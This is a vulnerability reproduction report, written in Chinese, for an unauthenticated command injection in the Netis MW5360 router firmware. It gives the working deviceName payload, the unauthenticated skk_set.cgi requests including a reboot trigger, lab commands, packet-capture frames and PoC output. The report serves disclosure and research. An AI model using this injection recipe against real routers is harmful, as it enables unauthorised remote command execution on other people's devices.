# VULN-mw5360-36-cmdinj-devicename-hostname —— Netis MW5360 V1.0.1.7563 未授权 deviceName 命令注入（cscripts startup.sh hostname）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563
  （镜像 digest `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞：厂商 `/bin/script/*.sh` 全是指向 `/bin/script/cscripts`（MIPS32-LE ELF，173.2 KB）的
  符号链接。`startup.sh` 分支 `call_startup`（0x4112c0，开机时由 `/etc/init.d/rcS` 第 50 行
  `/bin/script/startup.sh $restore_tag &` 拉起）把 MIB 的 `deviceName`（oid 0x158）不加引号地
  拼进 `RunSystemCmd("hostname %s &", deviceName)`（0x4113f4，startup.c 行 0x2ac）。
  `hostname %s &` 交给 `/bin/sh`，`;` 断句后执行后续命令 —— **CWE-78**（OS Command Injection）。
- 入口：未认证 `POST /cgi-bin/skk_set.cgi`，表单 `time_set=1&deviceName=a;echo${IFS}RV-a774de06691bcdb421ff986a>/tmp/r36;#`（`time_set=1`
  仅用于选中 setter 表项，loop_set 按字段名 `deviceName` 写 oid 0x158）。攻击者随后让设备重启
  （管理端重启，或同一 `skk_set` 的未认证分支 `reboot_set=1` → 0x419878 分支 →
  `RunSystemCmd("reboot")` 0x4198a8），开机 rcS 调 `startup.sh 1` → 注入执行。
  全程不带 Cookie，`skk_get.cgi?...app=routerState` 返回 `"login_flag":"0"`。
- 证据：
  - `evidence/VULN-mw5360-36-cmdinj-devicename-hostname.pcap` —— 80 帧，46684 字节，sha256
    `e662b9ecc320be794e62fe83579ecd01441af287b3128efbba217f9c29e47e4f`，
    本次运行 nonce `RV-a774de06691bcdb421ff986a`（PCAP 原始字节中出现 6 次）
  - `poc/vuln-mw5360-36-cmdinj-devicename-hostname.py` —— 末行 `REPRO_VERDICT: PASS ...`
  - 本报告
- CVSS 3.1：`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8 (Critical)**
  （网络可达、无需认证、无需交互；命令以 cgi 进程身份在路由器上执行）

## 2. 前置条件与边界

- **无需认证**：PoC 从始至终不带 Cookie，`skk_get.cgi?...app=routerState` 返回
  `"login_flag":"0"`。`skk_set.cgi` 的默认 MIB 未授权可达性见 VULN-mw5360-11。
- **字段**：`deviceName` 是 65 字节字符串（mib_table：oid 0x158，type 2，pMib+0x1b，size 65）。
  payload 50 字符，不截断：`a;echo${IFS}RV-a774de06691bcdb421ff986a>/tmp/r36;#`。
- **触发需要一次重启**：`call_startup` 只由 rcS 开机脚本调（`/etc/init.d/rcS` 第 50 行），
  另外 `startup.sh` 需要 argv[1]（`$restore_tag`，rcS 第 16 行 `restore_tag=1` / 第 28 行
  `restore_tag=2`）——不带参数会 `lw ($argv)` 空指针崩。未认证的重启路径是 `skk_set` 表项
  `reboot_set`（`skk_set` 0x419878..0x4198a8：apmib_update(4) → USB_Device_Down →
  RunSystemCmd("reboot")）。本 lab 容器里这条请求把 CGI 进程挂在了 `hrtimer_nanosleep`
  （该 CGI 进程的 `/proc/PID/wchan` 显示 hrtimer_nanosleep），容器也没有真的重启（无 CAP_SYS_BOOT）——**reboot 这一步是本 lab
  唯一没能在容器内跑通的环节**，真机上的重启由设备自己完成。
- **lab 的 binfmt 限制（lab 特有，必须披露）**：本镜像容器里 vendor `startup.sh`（cscripts
  的 ELF，`e_ident[8]=1`）不能被 `/bin/sh` 直接 exec —— qemu-mipsel 的 binfmt_misc magic
  要求 `e_ident[8]=0`，rcS 的 `startup.sh` 一步在本 lab 里以 exec-format 错误失败。PoC 因此用

      docker exec mw5360_cscr_6 /hostbin/busybox timeout 8 \
          /qemu-mipsel-static /bin/script/startup.sh 1

  直接跑同一个 vendor 脚本，并传 rcS 的 argv（1）。脚本到 "Detecting tty devices status ..."
  后一直循环，所以用 busybox timeout 截断——`hostname` 这一行在进循环之前已执行（见 §5.2 输出）。
- **与 VULN-mw5360-27 的区别**：VULN-27 是 netis.cgi 的 `QuickAfter` 把 `domainName`
  拼进 `echo '%s' > /proc/rtl_dnstrap/domain_name`（单引号内逃逸）。本条是 cscripts
  `startup.sh` 的 `deviceName` → `hostname %s &`（无引号）。不同二进制、不同字段、不同 sink。
  （cscripts startup.sh 里也有一个 `domainName` 的 `echo '%s' > %s`  sink（0x4260ac），
  不在本条申报范围。）

## 3. 复现环境

- 镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
  （镜像名按 `docker images` 自发现，tag `:1.0.1.7563`；命名空间前缀按脱敏规则不写出）
- 固件：`MW5360_V1.0.1.7563`，sha256
  `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacbcef6e5729421996c2025f`；`/bin/script/cscripts`
  sha256 `db1785468dd2ac6080c9b3262340c307ce48be49f652bd7eb23dc60b7559f982`
- 容器：`docker run -itdP --name mw5360_cscr_6 $IMG`，`docker port mw5360_cscr_6 80/tcp`
  → 宿主端口 56541；`/login.html` 返回 200 后开始
- 观测：容器只 `EXPOSE 80/tcp`，PoC 用 `docker exec mw5360_cscr_6 /hostbin/busybox sh -c "cat /tmp/r36"`
  读容器内标记文件（lab 观测手段）

## 4. 可重跑步骤

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 1) 全新容器
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E 'netis-mw5360:1\.0\.1\.7563$' | head -1)
docker run -itdP --name mw5360_cscr_6 "$IMG"
PORT=$(docker port mw5360_cscr_6 80/tcp | sed 's/.*://')
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:$PORT/login.html

# 2) 手动跑 PoC（可选）
python3 poc/vuln-mw5360-36-cmdinj-devicename-hostname.py --target http://127.0.0.1:$PORT

# 3) 一体化抓包 + 严格验证（写 MANIFEST 即 PASS）
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-36-cmdinj-devicename-hostname.py \
    --target http://127.0.0.1:$PORT --cve VULN-mw5360-36-cmdinj-devicename-hostname \
    --iface lo0 --capture-port $PORT --max-secs 60 --update-manifest
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-36-cmdinj-devicename-hostname.pcap`，80 帧，46684 字节
- sha256：`e662b9ecc320be794e62fe83579ecd01441af287b3128efbba217f9c29e47e4f`
- nonce：`RV-a774de06691bcdb421ff986a`，PCAP 原始字节出现 6 次（4 个请求的 `X-Repro-Nonce`
  头 + frame 46 请求体里的 payload + frame 59 的 skk_get 响应回显）
- 请求/响应帧（`tshark -r ... -d tcp.port==56541,http -Y http`）：

```
frame  5  GET  /cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState -> frame 23  200
frame 32  POST /cgi-bin/skk_set.cgi  body=time_set=1&deviceName=MW5360          -> frame 37  200
frame 46  POST /cgi-bin/skk_set.cgi  body=time_set=1&deviceName=
             a%3Becho%24%7BIFS%7DRV-a774de06691bcdb421ff986a%3E%2Ftmp%2Fr36%3B%23
                                                                                -> frame 51  200
frame 59  GET  /cgi-bin/skk_get.cgi                                             -> frame 77  200
```

- frame 46 的请求体解码后是 `time_set=1&deviceName=a;echo${IFS}RV-a774de06691bcdb421ff986a>/tmp/r36;#`
- 4 个请求全部带 `X-Repro-Nonce: RV-a774de06691bcdb421ff986a`；整段会话没有 `Cookie:` 头

### 5.2 PoC 输出（本次抓包 run，同 nonce）

```
[PASS] baseline: marker does not contain this run's nonce: marker=/tmp/r36 content=''
[PASS] unauthenticated: routerState login_flag=0 (no Cookie sent): HTTP 200 login_flag=0
[PASS] control: benign deviceName=MW5360 -> SUCCESS, startup.sh writes no nonce: HTTP 200 body='["SUCCESS"]' marker=''
[PASS] control: payload stored in MIB but startup.sh not run -> no nonce: HTTP 200 body='["SUCCESS"]' marker=''
[PASS] deviceName in MIB equals the payload (skk_get): HTTP 200 payload_len=50
startup.sh output tail: ' 20:05:39  Detecting tty devices status ...  ... 20:05:42 ...'
[PASS] trigger: startup.sh ran the injected command - marker contains the nonce: marker=/tmp/r36 content='RV-a774de06691bcdb421ff986a'
REPRO_VERDICT: PASS ...
```

（`startup.sh` 走到 "Detecting tty devices status ..." 循环后被 busybox timeout 截断；
`hostname` 的 RunSystemCmd 在进循环之前已经跑过——同一输出在循环之前有一行
`hostname: sethostname: Operation not permitted`，本 lab 无 CAP_SYS_ADMIN。）

### 5.3 关键响应 / 产物

- frame 37 / 51 的响应 body 均为 `["SUCCESS"]`
- 触发后 `skk_get.cgi` 的 JSON 里
  `"deviceName":"a;echo${IFS}RV-a774de06691bcdb421ff986a>/tmp/r36;#"`
  —— 证明提交值确实写进 MIB 的 deviceName（oid 0x158），`call_startup` 再
  `apmib_get(0x158)` 读回并送进 `RunSystemCmd`
- 触发后容器内 `/tmp/r36` 内容精确等于本次 nonce

### 5.4 静态依据

`/bin/script/cscripts`（MIPS32-LE，基址 0x400000）：

- 脚本分发表 0x43b290（8 字节表项 {name, fn}）：第 14 项 `startup.sh` → 0x4112c0
  （`call_startup`）
- `call_startup`（0x4112c0）：
  - 0x411318 `RunSystemCmd("export=$PATH:/sbin")`（字符串 0x426078）
  - 0x4113c8 `apmib_get(0x158, $fp+0x24)` —— deviceName（65 字节）
  - 0x4113d4 `sw $fp+0x24, 0x10($sp)`；0x4113f4 `RunSystemCmd(0x42609c = "hostname %s &",
    0x4256b0 "startup.c", 0x426230 "call_startup", 0x2ac, deviceName)`
  - 之后才走 `apmib_get(0x15c)/0x159` → `echo '%s' > /proc/rtl_dnstrap/domain_name`
    （0x4260ac / 0x4260bc）等
- `/etc/init.d/rcS`：第 16 行 `restore_tag=1`，第 50 行 `/bin/script/startup.sh $restore_tag &`
- `/bin/netis.cgi.mips`（基址 0x400000）：
  - `skk_set` 的成功分支里，handler 返回 0x7f → 0x419878：`apmib_update(4)`（0x41987c）→
    `USB_Device_Down`（0x419884）→ `RunSystemCmd("reboot")`（0x4198a8，skk_set.c 行 0xd62）。
    `reboot_set` 表项（0x43b2a0 里的第 64 项）即走这一支。
  - `loop_set`（0x41653c / 子函数 0x41552c）按表单字段名写 MIB：`deviceName` → oid 0x158，
    type 2，pMib+0x1b，size 65。
  - libapmib `mib_table`（0x49bcc 起）：0x158 deviceName type 2 size 65。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | 读 `/tmp/r36` | 不含本次 nonce | 空（文件不存在） |
| 未登录态 | `GET skk_get.cgi?...routerState` | `login_flag=0` | `login_flag=0` |
| 对照 1 | `time_set=1&deviceName=MW5360` → 跑 startup.sh 1 | `["SUCCESS"]`，无 nonce 落盘 | `["SUCCESS"]`，marker 空 |
| 对照 2 | 同一 POST 换成 payload，但不跑 startup.sh | `["SUCCESS"]`，无 nonce 落盘 | `["SUCCESS"]`，marker 空 |
| 字段确认 | `GET skk_get.cgi` | `deviceName` == payload | 命中 |
| 触发 | 跑 startup.sh 1（qemu 直接调用） | `/tmp/r36` == 本次 nonce | `RV-a774de06691bcdb421ff986a` |

判定：同时满足「对照不落 nonce + 触发后 `/tmp/r36` 精确等于本次 nonce + PCAP 含本次 nonce」
→ PASS（repro-verify 严格判读，exit 0）。

## 7. 没测 / 未成功的部分（如实边界）

- **未测真实设备**：只在本 Docker lab（qemu-mipsel-static 11.1.2）上验证。
- **reboot 一步未在 lab 跑通**：`skk_set` 的 `reboot_set=1` 分支在容器里把 CGI 挂在了
  `hrtimer_nanosleep`，容器没重启（无 CAP_SYS_BOOT）。真机上重启后 rcS → startup.sh 是
  厂商 rootfs 原样的 `/etc/init.d/rcS` 第 50 行；这一步是按代码路径推断，未在容器内观察到。
- **触发步骤在 lab 由 PoC 代跑 vendor 脚本**（binfmt 限制，见 §2），并传 argv 1（rcS 的
  restore_tag）；真机上由 rcS 自己拉起。
- **startup.sh 会在 tty 检测处死循环**（lab 里没有 tty），timeout 8 是这条观测所需；
  真机上该脚本会继续往下跑。
- **未穷举 cscripts 其它 subcommand 的其它字段**；同 binary 的 domainName echo sink 未申报。
- **未测认证态**，未测 MIB 持久化（apmib 保存到 flash）对重启后的影响。

## 8. 参考

- 静态工具：`agents/cscr/cs_dis.py`、`cxref.py`、`dumprange.py`（capstone）
- 同固件其他交付：`REPORT-VULN-mw5360-27-cmdinj-quickset-domainname.md`（domainName 注入，
  netis.cgi 侧）、`REPORT-VULN-mw5360-11-unauth-passwd-change.md`（同 skk_set 未授权入口）、
  `REPORT-VULN-mw5360-34-cmdinj-ntpservip.md`、`REPORT-VULN-mw5360-35-cmdinj-password-chpasswd.md`
  （本轮另两条 cscripts 注入）
